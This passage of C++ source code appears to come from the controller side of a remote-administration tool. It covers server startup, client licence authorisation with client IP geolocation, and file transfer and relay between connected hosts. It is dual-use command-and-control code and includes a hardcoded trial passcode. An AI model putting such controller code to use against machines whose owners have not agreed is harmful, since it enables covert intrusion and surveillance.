    AUTO_TICK(200, "");
    UINT ret = 0;
    if ( (ret = THIS_APP->StartServer(NotifyProc, OfflineProc, nPort, nMaxConnection, method)) !=0 ) {
        Mprintf("======> StartServer Failed \n");
        char cmd[200];
        sprintf_s(cmd, "for /f \"tokens=5\" %%i in ('netstat -ano ^| findstr \":%s \"') do @echo %%i", nPort.c_str());
        std::string output = exec(cmd);
        output.erase(std::remove(output.begin(), output.end(), '\r'), output.end());
        if (!output.empty()) {
            std::vector<std::string> lines = splitByNewline(output);
            std::sort(lines.begin(), lines.end());
            auto last = std::unique(lines.begin(), lines.end());
            lines.erase(last, lines.end());

            std::string pids;
            for (const auto& line : lines) {
                pids += line + ",";
            }
            if (!pids.empty()) {
                pids.back() = '?';
            }
            if (IDYES == THIS_APP->MessageBox(_L(_T("调用函数StartServer失败! 错误代码:")) + CString(std::to_string(ret).c_str()) +
                                              _L(_T("\r\n是否关闭以下进程重试: ")) + pids.c_str(), _TR("提示"), MB_YESNO)) {
                for (const auto& line : lines) {
                    auto cmd = std::string("taskkill /f /pid ") + line;
                    exec(cmd.c_str());
                }
                return Activate(nPort, nMaxConnection, method);
            }
        } else
            THIS_APP->MessageBox(_L(_T("调用函数StartServer失败! 错误代码:")) + CString(std::to_string(ret).c_str()));
        return FALSE;
    }

    ShowMessage(_TR("使用提示"), _TR("严禁用于非法侵入、控制、监听他人设备等违法行为"));
    CString strTemp;
    strTemp.FormatL("监听端口: %s成功", nPort.c_str());
    ShowMessage(_TR("操作成功"),strTemp);
    return TRUE;
}


BOOL CALLBACK CMy2015RemoteDlg::NotifyProc(CONTEXT_OBJECT* ContextObject)
{
    if (!g_2015RemoteDlg || g_2015RemoteDlg->isClosed) {
        return FALSE;
    }
    int cmd = ContextObject->GetBYTE(0);
    AUTO_TICK(50, std::to_string(cmd));

    DialogBase* Dlg = (DialogBase*)ContextObject->hDlg;
    if (Dlg) {
        if (!IsWindow(Dlg->GetSafeHwnd()) || Dlg->IsClosed())
            return FALSE;
        Dlg->MarkReceiving(true);
        Dlg->OnReceiveComplete();
        Dlg->MarkReceiving(false);
    } else {
        HANDLE hEvent = USING_EVENT ? CreateEvent(NULL, TRUE, FALSE, NULL) : NULL;
        if (USING_EVENT && !hEvent) {
            Mprintf("===> NotifyProc CreateEvent FAILED: %p <===\n", ContextObject);
            return FALSE;
        }
        if (!g_2015RemoteDlg->PostMessage(WM_HANDLEMESSAGE, (WPARAM)hEvent, (LPARAM)ContextObject)) {
            Mprintf("===> NotifyProc PostMessage FAILED: %p <===\n", ContextObject);
            if (hEvent) SAFE_CLOSE_HANDLE(hEvent);
            return FALSE;
        }
        if (hEvent) {
            HANDLE handles[2] = { hEvent, g_2015RemoteDlg->m_hExit };
            DWORD result = WaitForMultipleObjects(2, handles, FALSE, INFINITE);
            if (result == WAIT_FAILED) {
                DWORD err = GetLastError();
                Mprintf("NotifyProc WaitForMultipleObjects failed, error=%lu\n", err);
            }
        }
    }
    return TRUE;
}


BOOL CALLBACK CMy2015RemoteDlg::OfflineProc(CONTEXT_OBJECT* ContextObject)
{
    if (!g_2015RemoteDlg || g_2015RemoteDlg->isClosed)
        return FALSE;

    SOCKET nSocket = ContextObject->sClientSocket;

	CDialogBase* p = (CDialogBase*)ContextObject->hDlg;
	if (ContextObject->hWnd && ::IsWindow(ContextObject->hWnd) && p && p->ShouldReconnect()) {
		::PostMessageA(ContextObject->hWnd, WM_DISCONNECT, 0, 0);
		ContextObject->hDlg = NULL;
		ContextObject->hWnd = NULL;
	}

    // Fix use-after-free: Remove from m_HostList BEFORE returning.
    // After this function returns, MoveContextToFreePoolList() will free the context.
    // If we only post a message, the timer could fire and iterate m_HostList
    // before OnUserOfflineMsg runs, causing crash when accessing freed memory.
    //
    // Allocate OfflineInfo on heap to pass context data to UI thread safely.
    OfflineInfo* info = new OfflineInfo();

    EnterCriticalSection(&g_2015RemoteDlg->m_cs);
    // Copy info before removing (context will be freed after this function returns)
    info->hWnd = ContextObject->hWnd;
    info->ip = ContextObject->GetClientData(ONLINELIST_IP);
    auto tm = ContextObject->GetAliveTime();
    info->aliveInfo = tm >= 86400 ? floatToString(tm / 86400.f) + " d" :
                      tm >= 3600 ? floatToString(tm / 3600.f) + " h" :
                      tm >= 60 ? floatToString(tm / 60.f) + " m" : floatToString(tm) + " s";

    // Remove from host list and pending online queue
    info->hasLogin = g_2015RemoteDlg->RemoveFromHostList(ContextObject);
    auto& pending = g_2015RemoteDlg->m_PendingOnline;
    auto it = std::find(pending.begin(), pending.end(), (context*)ContextObject);
    if (it != pending.end()) {
        pending.erase(it);
    }
    g_2015RemoteDlg->m_PendingOffline.push_back((int)nSocket);
    LeaveCriticalSection(&g_2015RemoteDlg->m_cs);

    // Post message with copied info (OnUserOfflineMsg will delete info)
    if (!g_2015RemoteDlg->PostMessage(WM_USEROFFLINEMSG, (WPARAM)info, 0)) {
        delete info;  // Prevent memory leak if PostMessage fails
    }

    ContextObject->hDlg = NULL;
    ContextObject->hWnd = NULL;

    return TRUE;
}


LRESULT CMy2015RemoteDlg::OnHandleMessage(WPARAM wParam, LPARAM lParam)
{
    HANDLE hEvent = (HANDLE)wParam;
    CONTEXT_OBJECT* ContextObject = (CONTEXT_OBJECT*)lParam;
    MessageHandle(ContextObject);
    if (hEvent) {
        SetEvent(hEvent);
        SAFE_CLOSE_HANDLE(hEvent);
    }
    return S_OK;
}

std::string getDateStr(int daysOffset = 0)
{
    // 获取当前时间点
    std::time_t now = std::time(nullptr);

    // 加上指定的天数（可以为负）
    now += static_cast<std::time_t>(daysOffset * 24 * 60 * 60);

    std::tm* t = std::localtime(&now);

    std::ostringstream oss;
    oss << std::setfill('0') << std::setw(4) << (t->tm_year + 1900)
        << std::setw(2) << (t->tm_mon + 1)
        << std::setw(2) << t->tm_mday;

    return oss.str();
}

bool SendData(void* user, FileChunkPacket* chunk, BYTE* data, int size)
{
    CONTEXT_OBJECT* ctx = (CONTEXT_OBJECT*)user;
    if (!ctx->Send2Client(data, size)) {
        return false;
    }
    CDlgFileSend* dlg = (CDlgFileSend*)ctx->hDlg;
    if (!dlg) return false;
    BYTE* name = data + sizeof(FileChunkPacket);
    dlg->UpdateProgress(CString((char*)name, chunk->nameLength), FileProgressInfo(chunk));

    return true;
}

bool SendDataV2(void* user, FileChunkPacketV2* chunk, BYTE* data, int size)
{
    CONTEXT_OBJECT* ctx = (CONTEXT_OBJECT*)user;
    if (!ctx->Send2Client(data, size)) {
        return false;
    }
    CDlgFileSend* dlg = (CDlgFileSend*)ctx->hDlg;
    if (!dlg) return false;
    BYTE* name = data + sizeof(FileChunkPacketV2);
    dlg->UpdateProgress(CString((char*)name, (int)chunk->nameLength), FileProgressInfo(chunk));

    return true;
}

void delay_cancel(CONTEXT_OBJECT* ctx, int sec)
{
    if (!ctx) return;

    // 检查程序是否正在退出
    if (g_bAppExiting) return;

    CDlgFileSend* dlg = (CDlgFileSend*)ctx->hDlg;
    if (dlg) dlg->FinishFileSend(TRUE);

    // 分段睡眠，每 100ms 检查一次退出标志
    for (int i = 0; i < sec * 10 && !g_bAppExiting; i++) {
        Sleep(100);
    }

    // 再次检查退出标志
    if (g_bAppExiting) return;

    if (dlg && ::IsWindow(dlg->GetSafeHwnd()))
        dlg->PostMessageA(WM_CLOSE);
    ctx->hDlg = NULL;
    ctx->hWnd = NULL;
    ctx->CancelIO();
}

void FinishSend(void* user)
{
    CONTEXT_OBJECT* ctx = (CONTEXT_OBJECT*)user;
    // 需要等待客户端接收完成方可关闭
    std::thread(delay_cancel, ctx, 15).detach();
}

bool IsDateInRange(const std::string& startDate, const std::string& endDate)
{
    // 校验格式：必须是8位纯数字
    auto isValidDate = [](const std::string& date) -> bool {
        if (date.length() != 8)
            return false;
        for (char c : date)
        {
            if (c < '0' || c > '9')
                return false;
        }
        int month = std::stoi(date.substr(4, 2));
        int day = std::stoi(date.substr(6, 2));
        return (month >= 1 && month <= 12 && day >= 1 && day <= 31);
    };

    if (!isValidDate(startDate) || !isValidDate(endDate))
        return false;

    if (startDate > endDate)
        return false;

    SYSTEMTIME st;
    GetLocalTime(&st);

    char today[9];
    sprintf_s(today, "%04d%02d%02d", st.wYear, st.wMonth, st.wDay);

    return (today >= startDate && today <= endDate);
}

BOOL CMy2015RemoteDlg::AuthorizeClient(context* ctx, const std::string& sn, const std::string& passcode, uint64_t hmac, bool* outExpired)
{
    if (outExpired) *outExpired = false;

    if (sn.empty() || passcode.empty() || hmac == 0) {
        return FALSE;
    }
    auto v = splitString(passcode, '-');
    if (v.size() == 6 || v.size() == 7) {
        std::vector<std::string> subvector(v.end() - 4, v.end());
        std::string password = v[0] + " - " + v[1] + ": " + GetPwdHash() + (v.size() == 6 ? "" : ": " + v[2]);
        std::string finalKey = deriveKey(password, sn);
        std::string hash256 = joinString(subvector, '-');
        std::string fixedKey = getFixedLengthID(finalKey);
        if (hash256 != fixedKey)
            return FALSE;
    }

    static const char* superAdmin = getenv(BRAND_ENV_VAR);
    std::string pwd = superAdmin ? superAdmin : m_superPass;
    if (pwd.empty()) {
        Mprintf("请设置环境变量 " BRAND_ENV_VAR " 来给下级授权!\n");
    }
    BOOL b = VerifyMessage(pwd, (BYTE*)passcode.c_str(), passcode.length(), hmac);
    if (!b) return FALSE;
    auto list = StringToVector(passcode, '-', 2);
    BOOL valid = IsDateInRange(list[0], list[1]);
    std::string hmacStr = std::to_string(hmac);

    // 授权过期，更新或创建记录并标记为过期
    if (!valid) {
        Mprintf("授权已过期: %s\n", sn.c_str());
        if (outExpired) *outExpired = true;  // 签名有效但已过期
        if (ctx != nullptr) {
            std::string ip = ctx->GetClientData(ONLINELIST_IP);
            std::string location = m_IPConverter ? m_IPConverter->GetGeoLocation(ip) : "";
            std::string machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME);
            UpdateLicenseActivity(sn, passcode, hmacStr, ip, location, machineName);
        } else {
            UpdateLicenseActivity(sn, passcode, hmacStr);
        }
        SetLicenseStatus(sn, LICENSE_STATUS_EXPIRED);
        return FALSE;
    }

    // 检查授权是否已被撤销
    if (IsLicenseRevoked(sn)) {
        Mprintf("授权已被撤销: %s\n", sn.c_str());
        return FALSE;
    }

    // 授权成功时更新 license 活跃信息
    if (ctx != nullptr) {
        std::string ip = ctx->GetClientData(ONLINELIST_IP);
        std::string location = m_IPConverter ? m_IPConverter->GetGeoLocation(ip) : "";
        std::string machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME);
        UpdateLicenseActivity(sn, passcode, hmacStr, ip, location, machineName);
    } else {
        UpdateLicenseActivity(sn, passcode, hmacStr);
    }

    return TRUE;
}

BOOL CMy2015RemoteDlg::AuthorizeClientV2(context* ctx, const std::string& sn, const std::string& passcode, const std::string& hmacV2, bool* outExpired)
{
    if (outExpired) *outExpired = false;

    if (sn.empty() || passcode.empty() || hmacV2.empty()) {
        return FALSE;
    }

    // 检查 V2 前缀
    if (hmacV2.substr(0, 3) != "v2:") {
        Mprintf("V2 HMAC 格式错误: %s\n", hmacV2.c_str());
        return FALSE;
    }

    // 检查公钥是否已配置（全零表示未配置）
    bool keyConfigured = false;
    for (int i = 0; i < 64; i++) {
        if (g_LicensePublicKey[i] != 0) {
            keyConfigured = true;
            break;
        }
    }
    if (!keyConfigured) {
        Mprintf("V2 公钥未配置，无法验证 V2 授权\n");
        return FALSE;
    }

    // 使用 V2 验证
    BOOL b = verifyPasswordV2(sn, passcode, hmacV2, g_LicensePublicKey);
    if (!b) {
        Mprintf("V2 签名验证失败: %s\n", sn.c_str());
        return FALSE;
    }

    auto list = StringToVector(passcode, '-', 2);
    BOOL valid = IsDateInRange(list[0], list[1]);

    // 授权过期
    if (!valid) {
        Mprintf("V2 授权已过期: %s\n", sn.c_str());
        if (outExpired) *outExpired = true;  // 签名有效但已过期
        if (ctx != nullptr) {
            std::string ip = ctx->GetClientData(ONLINELIST_IP);
            std::string location = m_IPConverter ? m_IPConverter->GetGeoLocation(ip) : "";
            std::string machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME);
            UpdateLicenseActivity(sn, passcode, hmacV2, ip, location, machineName);
        } else {
            UpdateLicenseActivity(sn, passcode, hmacV2);
        }
        SetLicenseStatus(sn, LICENSE_STATUS_EXPIRED);
        return FALSE;
    }

    // 检查授权是否已被撤销
    if (IsLicenseRevoked(sn)) {
        Mprintf("V2 授权已被撤销: %s\n", sn.c_str());
        return FALSE;
    }

    // 授权成功时更新 license 活跃信息
    if (ctx != nullptr) {
        std::string ip = ctx->GetClientData(ONLINELIST_IP);
        std::string location = m_IPConverter ? m_IPConverter->GetGeoLocation(ip) : "";
        std::string machineName = ctx->GetClientData(ONLINELIST_COMPUTER_NAME);
        UpdateLicenseActivity(sn, passcode, hmacV2, ip, location, machineName);
    } else {
        UpdateLicenseActivity(sn, passcode, hmacV2);
    }

    return TRUE;
}

BOOL IsTrail(const std::string& passcode)
{
    return passcode == "20260201-20280201-0020-be94-120d-20f9-919a";
}

BOOL IsLastDay(const std::string& passcode, const std::string& renewalPasscode) {
    bool isLastDay = false;
    // 使用有效的 passcode（续期后的优先）
    std::string effectivePasscode = renewalPasscode.empty() ? passcode : renewalPasscode;
    if (effectivePasscode.length() >= 17 && effectivePasscode[8] == '-') {
        // 提取 endDate: YYYYMMDD (位置 9-16)
        std::string endDateStr = effectivePasscode.substr(9, 8);
        // 获取今天的日期
        time_t now = time(nullptr);
        struct tm tm_now;
        gmtime_s(&tm_now, &now);
        char today[9];
        strftime(today, sizeof(today), "%Y%m%d", &tm_now);
        isLastDay = (endDateStr == today);
    }
    return isLastDay;
}

VOID CMy2015RemoteDlg::MessageHandle(CONTEXT_OBJECT* ContextObject)
{
    if (isClosed) {
        return;
    }
    clock_t tick = clock();
    unsigned cmd = ContextObject->InDeCompressedBuffer.GetBYTE(0);
    LPBYTE szBuffer = ContextObject->InDeCompressedBuffer.GetBuffer();
    unsigned len = ContextObject->InDeCompressedBuffer.GetBufferLen();
    // 【L】：主机上下线和授权
    // 【x】：对话框相关功能
    switch (cmd) {
    case TOKEN_CLIENT_MSG: {
        ClientMsg *msg =(ClientMsg*)ContextObject->InDeCompressedBuffer.GetBuffer(0);
        PostMessageA(WM_SHOWERRORMSG, (WPARAM)new CString(_L(msg->text)), (LPARAM)new CString(_L(msg->title)));
        break;
    }
    case TOKEN_AUTH: {
        BOOL valid = FALSE;
        std::string version;
        std::string authStr;  // Authorization 字符串
        std::string passcode;
        std::string renewalPasscode, renewalHmac;  // 续期信息
        if (len > 20) {
            std::string sn(szBuffer + 1, szBuffer + 20); // length: 19
            passcode = std::string(szBuffer + 20, szBuffer + 62); // length: 42
            uint64_t hmac = len > 64 ? *((uint64_t*)(szBuffer+62)) : 0;
            version = len >= 80 ? std::string((char*)szBuffer + 70, (char*)szBuffer + 80) : "";
            // 去除末尾的空字符
            while (!version.empty() && version.back() == '\0')
                version.pop_back();

            // 检查是否为 V2 授权（hmac == 0 且有 V2 HMAC 字符串）
            std::string hmacV2;
            std::string pwdHash;
            size_t hmacV2End = 80;
            if (hmac == 0 && len > 80) {
                // V2 HMAC 字符串在 offset 80 处（null-terminated）
                hmacV2 = std::string((char*)szBuffer + 80);
                // 去除末尾空字符
                while (!hmacV2.empty() && hmacV2.back() == '\0')
                    hmacV2.pop_back();
                hmacV2End = 80 + hmacV2.length() + 1;  // +1 for null terminator
            }

            // 解析 pwdHash（在 hmacV2 之后，64 字节）
            if (len >= hmacV2End + 64) {
                pwdHash = std::string((char*)szBuffer + hmacV2End, 64);
            } 

            // 统一的 V1/V2 授权验证
            std::string ip = ContextObject->GetPeerName();
            auto [authorized, isV2, isTrail, expired] = VerifyClientAuth(NULL, sn, passcode, hmac, hmacV2, ip, "AUTH");
            valid = authorized;
            bool isV2Auth = !hmacV2.empty() && hmacV2.substr(0, 3) == "v2:";

            // 生成续期信息（如果有预设续期且 pwdHash 有效）
            // 支持已过期但签名有效的授权续期（前提：有预设续期）
            if ((valid || expired) && !pwdHash.empty()) {
                auto renewal = GenerateRenewalInfo(sn, passcode, pwdHash, isV2Auth);
                renewalPasscode = renewal.first;
                renewalHmac = renewal.second;

                // 如果是过期授权且成功生成续期，则视为有效（允许续期）
                if (expired && !renewalPasscode.empty()) {
                    valid = TRUE;
                    Mprintf("[TOKEN_AUTH] 已过期授权续期: %s\n", sn.c_str());
                }
            }

            // 构建 Authorization（多层授权）
            if (valid) {
                if (isV2Auth) {
                    // V2 授权请求：总是返回 Authorization（以便客户端更新）
                    // 心跳续期没有 Authorization 字段，所以 TOKEN_AUTH 必须返回
                    // 如果有续期，使用续期后的 passcode
                    std::string effectivePasscode = renewalPasscode.empty() ? passcode : renewalPasscode;
                    authStr = BuildAuthorizationResponse(sn, effectivePasscode, pwdHash, true);
                } else {
                    // V1 授权请求（pwdHash 参数在 V1 模式下不使用，传空字符串）
                    authStr = BuildAuthorizationResponse(sn, passcode, "", false);
                }
            }
        } else {
            Mprintf("授权数据长度不足: %u\n", len);
        }

        // 构建响应：[valid:4][message\0][authorization\0][renewal_passcode\0][renewal_hmac\0][frp_config\0][reserved\0]
        char resp[800] = { 0 };  // 增加缓冲区大小以容纳 frpConfig
        memcpy(resp, &valid, sizeof(valid));

        std::string msgStr;
        if (valid) {
            bool isLastDay = IsLastDay(passcode, renewalPasscode);
            msgStr = isLastDay ? _TR("此程序授权即将到期，请联系管理员续期") : _TR("此程序已获授权，请遵守授权协议，感谢合作");
        } else {
            msgStr = _TR("未获授权或消息哈希校验失败，可能有使用限制");
        }
        // 版本比较：如果服务端版本更高或客户端未上报版本，追加升级提醒
        if (valid && (version.empty() || version < VERSION_STR)) {
            msgStr += _TR("。最新版本 v");
            msgStr += VERSION_STR;
            msgStr += _TR("，请自行下载或联系管理员");
        }
        size_t offset = 4;
        memcpy(resp + offset, msgStr.c_str(), min(msgStr.length(), sizeof(resp) - offset - 1));
        offset += msgStr.length() + 1;  // +1 for null terminator

        // Authorization 追加在 message 之后
        if (!authStr.empty() && offset + authStr.length() + 1 < sizeof(resp)) {
            memcpy(resp + offset, authStr.c_str(), authStr.length() + 1);
            offset += authStr.length() + 1;
        } else {
            offset += 1;  // 空的 authorization，只占一个 null terminator
        }

        // 续期信息追加在 authorization 之后
        if (!renewalPasscode.empty() && offset + renewalPasscode.length() + 1 + renewalHmac.length() + 1 < sizeof(resp)) {
            memcpy(resp + offset, renewalPasscode.c_str(), renewalPasscode.length() + 1);
            offset += renewalPasscode.length() + 1;
            memcpy(resp + offset, renewalHmac.c_str(), renewalHmac.length() + 1);
            offset += renewalHmac.length() + 1;
        } else {
            // 空的续期信息，占两个 null terminator
            offset += 2;
        }

        // FRP 配置追加在续期信息之后（仅当授权有效时）
        std::string frpConfig;
        if (valid && len > 20) {
            std::string snForFrp(szBuffer + 1, szBuffer + 20);
            // 去除末尾空字符
            while (!snForFrp.empty() && snForFrp.back() == '\0')
                snForFrp.pop_back();
            frpConfig = LoadLicenseFrpConfig(snForFrp);
        }
        if (!frpConfig.empty() && offset + frpConfig.length() + 1 < sizeof(resp)) {
            memcpy(resp + offset, frpConfig.c_str(), frpConfig.length() + 1);
            offset += frpConfig.length() + 1;
        } else {
            offset += 1;  // 空的 frpConfig
        }

        // Reserved 字段（预留，当前为空）
        offset += 1;  // 空的 reserved

        ContextObject->Send2Client((PBYTE)resp, sizeof(resp));
        break;
    }
    case COMMAND_GET_FILE: {
        // 发送文件
        std::string dir = (char*)(szBuffer + 1);
        char* ptr = (char*)szBuffer + 1 + dir.length() + 1;
        auto md5 = CalcMD5FromBytes((BYTE*)ptr, len - 2 - dir.length());
        if (!m_CmdList.PopCmd(md5)) {
            Mprintf("【警告】文件传输指令非法或已过期: %s\n", md5.c_str());
            ContextObject->CancelIO();
            break;
        }
        auto files = *ptr ? ParseMultiStringPath(ptr, len - 2 - dir.length()) : std::vector<std::string> {};
        if (!files.empty()) {
            CDlgFileSend* dlg = new CDlgFileSend(this, ContextObject->GetServer(), ContextObject, TRUE);
            dlg->Create(IDD_DIALOG_FILESEND, GetDesktopWindow());
            dlg->ShowWindow(SW_HIDE);
            ContextObject->hDlg = dlg;
            ContextObject->hWnd = dlg->GetSafeHwnd();
            std::string hash = GetPwdHash(), hmac = GetHMAC(100);
            std::thread(FileBatchTransferWorker, files, dir, ContextObject, SendData, FinishSend,
                        hash, hmac).detach();
        } else {
            ContextObject->CancelIO();
        }
        break;
    }
    case COMMAND_SEND_FILE: {
        // 接收文件
        if (ContextObject->hDlg == NULL) {
            CDlgFileSend* dlg = new CDlgFileSend(this, ContextObject->GetServer(), ContextObject, FALSE);
            dlg->Create(IDD_DIALOG_FILESEND, GetDesktopWindow());
            dlg->ShowWindow(SW_HIDE);
            ContextObject->hDlg = dlg;
            ContextObject->hWnd = dlg->GetSafeHwnd();
        }
        DialogBase* dlg = (DialogBase*)ContextObject->hDlg;
        dlg->OnReceiveComplete();

        break;
    }
    case COMMAND_SEND_FILE_V2: {
        // V2 文件传输（支持 C2C）
        FileChunkPacketV2* pkt = (FileChunkPacketV2*)szBuffer;

        if (pkt->dstClientID == 0) {
            // 目标是主控端：本地接收
            if (ContextObject->hDlg == NULL) {
                CDlgFileSend* dlg = new CDlgFileSend(this, ContextObject->GetServer(), ContextObject, FALSE);
                dlg->Create(IDD_DIALOG_FILESEND, GetDesktopWindow());
                dlg->ShowWindow(SW_HIDE);
                ContextObject->hDlg = dlg;
                ContextObject->hWnd = dlg->GetSafeHwnd();
            }
            // OnReceiveComplete() 会根据 cmd 字节自动判断 V1/V2
            DialogBase* dlg = (DialogBase*)ContextObject->hDlg;
            dlg->OnReceiveComplete();
        } else {
            // C2C：转发到目标客户端
            context* dstCtx = FindHost(pkt->dstClientID);
            if (dstCtx) {
                dstCtx->Send2Client(szBuffer, len);

                // 获取或创建进度对话框（和客户端->服务端相同方式）
                if (ContextObject->hDlg == NULL) {
                    CDlgFileSend* dlg = new CDlgFileSend(this, ContextObject->GetServer(), ContextObject, FALSE);
                    dlg->Create(IDD_DIALOG_FILESEND, GetDesktopWindow());
                    dlg->ShowWindow(SW_SHOW);
                    dlg->SetWindowText(_TR("C2C 文件传输"));
                    ContextObject->hDlg = dlg;
                    ContextObject->hWnd = dlg->GetSafeHwnd();
                }

                // 更新进度
                CDlgFileSend* dlg = (CDlgFileSend*)ContextObject->hDlg;
                if (dlg && dlg->GetSafeHwnd()) {
                    CString fileName((char*)(pkt + 1), pkt->nameLength);
                    FileProgressInfo info(pkt);
                    dlg->UpdateProgress(fileName, info);

                    // 最后一个文件的最后一个包
                    if (pkt->fileIndex + 1 == pkt->totalFiles &&
                        pkt->offset + pkt->dataLength >= pkt->fileSize) {
                        dlg->FinishFileSend(TRUE);
                    }
                }
            } else {
                Mprintf("[V2] C2C 转发失败: 目标 %llu 不在线\n", pkt->dstClientID);
            }
        }
        break;
    }
    case COMMAND_FILE_RESUME: {
        // V2 断点续传控制
        // 注意：有两种格式的包共用此命令:
        // - FileResumePacketV2 (49+ bytes): 单文件续传请求/响应
        // - FileResumeResponseV2 (23+ bytes): 批量续传查询响应
        // 通过包大小区分

        if (len >= sizeof(FileResumePacketV2)) {
            // 大包: 按 FileResumePacketV2 解析
            FileResumePacketV2* pkt = (FileResumePacketV2*)szBuffer;

            if (pkt->dstClientID == 0) {
                // 目标是主控端 - 客户端请求续传到主控端
                Mprintf("[V2] 收到断点续传请求: transferID=%llu, flags=0x%04X\n", pkt->transferID, pkt->flags);

                if (pkt->flags & FFV2_RESUME_REQ) {
                    // 客户端询问：你收到了多少？
                    // 获取本地接收状态并发送响应
                    TransferStateInfo info;
                    if (GetTransferState(pkt->transferID, pkt->fileIndex, info)) {
                        // 构建 RESUME_RESP 包
                        size_t rangeDataSize = info.receivedRanges.size() * sizeof(FileRangeV2);
                        size_t totalSize = sizeof(FileResumePacketV2) + rangeDataSize;
                        std::vector<uint8_t> respBuf(totalSize);

                        FileResumePacketV2* resp = (FileResumePacketV2*)respBuf.data();
                        resp->cmd = COMMAND_FILE_RESUME;
                        resp->transferID = pkt->transferID;
                        resp->srcClientID = 0;  // 主控端
                        resp->dstClientID = pkt->srcClientID;  // 回复给请求方
                        resp->fileIndex = pkt->fileIndex;
                        resp->fileSize = info.fileSize;
                        resp->receivedBytes = info.receivedBytes;
                        resp->flags = FFV2_RESUME_RESP;
                        resp->rangeCount = (uint16_t)info.receivedRanges.size();

                        // 写入区间数据
                        FileRangeV2* ranges = (FileRangeV2*)(respBuf.data() + sizeof(FileResumePacketV2));
                        for (size_t i = 0; i < info.receivedRanges.size(); i++) {
                            ranges[i].offset = info.receivedRanges[i].first;
                            ranges[i].length = info.receivedRanges[i].second;
                        }

                        ContextObject->Send2Client((LPBYTE)respBuf.data(), (int)totalSize);
                        Mprintf("[V2] 已发送续传响应: received=%llu/%llu, ranges=%zu\n",
                            info.receivedBytes, info.fileSize, info.receivedRanges.size());
                    } else {
                        // 没有找到传输状态，可能是全新传输或已完成
                        Mprintf("[V2] 未找到传输状态: transferID=%llu\n", pkt->transferID);
                        // 发送空响应，表示需要从头开始
                        FileResumePacketV2 resp = {};
                        resp.cmd = COMMAND_FILE_RESUME;
                        resp.transferID = pkt->transferID;
                        resp.srcClientID = 0;
                        resp.dstClientID = pkt->srcClientID;
                        resp.fileIndex = pkt->fileIndex;
                        resp.fileSize = 0;
                        resp.receivedBytes = 0;
                        resp.flags = FFV2_RESUME_RESP;
                        resp.rangeCount = 0;
                        ContextObject->Send2Client((LPBYTE)&resp, sizeof(resp));
                    }
                }
                else if (pkt->flags & FFV2_CANCEL) {
                    // 取消传输
                    CleanupResumeState(pkt->transferID);
                    Mprintf("[V2] 传输已取消: transferID=%llu\n", pkt->transferID);
                }
            } else if (pkt->srcClientID == 0 && (pkt->flags & FFV2_RESUME_REQ)) {
                // 服务端是源 - 客户端请求续传服务端发送的文件
                Mprintf("[V2] 收到服务端->客户端续传请求: transferID=%llu, received=%llu/%llu\n",
                    pkt->transferID, pkt->receivedBytes, pkt->fileSize);
                HandleFileResumeRequest(ContextObject, szBuffer, len);
            } else {
                // 转发到目标客户端
                context* dstCtx = FindHost(pkt->dstClientID);
                if (dstCtx) {
                    dstCtx->Send2Client(szBuffer, len);
                    Mprintf("[V2] 转发续传包: transferID=%llu -> %llu\n", pkt->transferID, pkt->dstClientID);
                } else {
                    Mprintf("[V2] 续传目标不在线: %llu\n", pkt->dstClientID);
                }
            }
        } else if (len >= sizeof(FileResumeResponseV2)) {
            // 小包: 按 FileResumeResponseV2 解析（批量续传查询响应）
            FileResumeResponseV2* resp = (FileResumeResponseV2*)szBuffer;

            if (resp->dstClientID == 0) {
                // 目标是服务端 - 处理客户端的续传响应
                Mprintf("[V2] 收到客户端续传响应: %u 个文件, srcClientID=%llu\n", resp->fileCount, resp->srcClientID);

                // 解析响应条目
                std::map<uint32_t, uint64_t> offsets;
                const uint8_t* ptr = szBuffer + sizeof(FileResumeResponseV2);
                const uint8_t* end = szBuffer + len;
                for (uint32_t i = 0; i < resp->fileCount && ptr + sizeof(FileResumeResponseEntryV2) <= end; i++) {
                    const FileResumeResponseEntryV2* entry = (const FileResumeResponseEntryV2*)ptr;
                    if (entry->receivedBytes > 0) {
                        offsets[entry->fileIndex] = entry->receivedBytes;
                        Mprintf("[V2] 文件 %u: 已接收 %llu 字节\n", entry->fileIndex, entry->receivedBytes);
                    }
                    ptr += sizeof(FileResumeResponseEntryV2);
                }

                // 设置全局续传偏移
                SetPendingResumeOffsets(offsets);
            } else {
                // 转发到目标客户端
                context* dstCtx = FindHost(resp->dstClientID);
                if (dstCtx) {
                    dstCtx->Send2Client(szBuffer, len);
                    Mprintf("[V2] 转发续传响应: -> %llu, %u 个文件\n", resp->dstClientID, resp->fileCount);
                } else {
                    Mprintf("[V2] 续传响应目标不在线: %llu\n", resp->dstClientID);
                }
            }
        } else {
            Mprintf("[V2] 续传包大小无效: %u\n", len);
        }
        break;
    }
    case COMMAND_C2C_PREPARE_RESP: {
        // C2C 准备响应（返回目标目录给发送方）
        if (len < sizeof(C2CPrepareRespPacket)) break;
        C2CPrepareRespPacket* resp = (C2CPrepareRespPacket*)szBuffer;

        if (resp->srcClientID == 0) {
            // 目标是主控端 - 本地处理（M2C 传输，保存目标目录）
            uint16_t pathLen = resp->pathLength;
            if (len >= sizeof(C2CPrepareRespPacket) + pathLen) {
                std::string targetDir((const char*)szBuffer + sizeof(C2CPrepareRespPacket), pathLen);
                Mprintf("[V2] 收到目标目录响应: transferID=%llu, dir=%s\n", resp->transferID, targetDir.c_str());
                // M2C 传输时主控端是发送方，保存目标目录用于续传查询
                // 转换 UTF-8 为宽字符存入全局 map
                int wlen = MultiByteToWideChar(CP_UTF8, 0, targetDir.c_str(), -1, nullptr, 0);
                std::wstring wideDir(wlen - 1, 0);
                MultiByteToWideChar(CP_UTF8, 0, targetDir.c_str(), -1, &wideDir[0], wlen);
                SetSenderTargetFolder(resp->transferID, wideDir);
            }
        } else {
            // C2C - 转发到源客户端
            context* srcCtx = FindHost(resp->srcClientID);
            if (srcCtx) {
                srcCtx->Send2Client(szBuffer, len);
                Mprintf("[V2] 转发目标目录响应: -> srcClient=%llu\n", resp->srcClientID);
            } else {
                Mprintf("[V2] 目标目录响应：源客户端不在线: %llu\n", resp->srcClientID);
            }
        }
        break;
    }
    case COMMAND_FILE_QUERY_RESUME: {
        // V2 续传查询（基于文件特征匹配）
        FileQueryResumeV2* query = (FileQueryResumeV2*)szBuffer;

        if (query->dstClientID == 0) {
            // 目标是主控端 - 本地处理
            auto response = HandleResumeQuery((const char*)szBuffer, len);
            if (!response.empty()) {
                ContextObject->Send2Client((LPBYTE)response.data(), (int)response.size());
                Mprintf("[V2] 已响应续传查询: %zu 字节\n", response.size());
